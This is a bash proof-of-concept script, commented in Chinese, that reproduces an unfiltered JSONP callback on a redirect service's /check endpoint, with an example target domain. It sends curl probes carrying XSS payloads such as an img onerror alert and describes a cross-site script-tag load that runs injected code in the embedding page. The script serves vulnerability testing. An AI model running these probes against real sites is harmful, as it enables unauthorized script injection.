#!/usr/bin/env bash
# 跳转壳 /check callback 零过滤（JSONP 脚本执行面）复现
# 用法: ./check-callback-jsonp.sh https://TARGET [http://PROXY]
set -u
T="${1:?target e.g. https://y3666.com}"
P="${2:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
CURL="curl -sk -A $UA"
[ -n "$P" ] && CURL="$CURL -x $P"

echo '--- 1) 基线（无 callback）'
$CURL "$T/check"; echo

echo '--- 2) callback=x 原样拼接'
$CURL "$T/check?callback=x"; echo

echo '--- 3) 引号/尖括号反射测试'
$CURL "$T/check?callback=%22%3E%3Cimg/src/onerror=alert(1)%3E"; echo

echo '--- 4) 响应头（看双 Content-Type / CSP / XCTO）'
$CURL -D- -o /dev/null "$T/check?callback=alert(1)"

echo '--- 5) OPTIONS 可达性'
$CURL -X OPTIONS "$T/check?callback=y"; echo

echo '--- 6) URL 编码是否被解码（不解码 = 原样回显 %3C）'
$CURL "$T/check?callback=a%3Cb%0Ac"; echo

cat <<'NOTE'
跨站加载验证（在攻击者页面执行）:
  <script src="https://TARGET/check?callback=window.__x=1//"></script>
  -> 加载后 window.__x === 1，脚本执行在嵌入方 origin。
顶层导航 goto('/check?callback=alert(1)//') 通常不执行：
  首个 Content-Type=application/octet-stream -> 浏览器按纯文本 <pre> 渲染。
影响上限：返回体为常量 {"code":"ok"}，不 Set-Cookie，壳本身无会话数据 -> 仅脚本注入面。
NOTE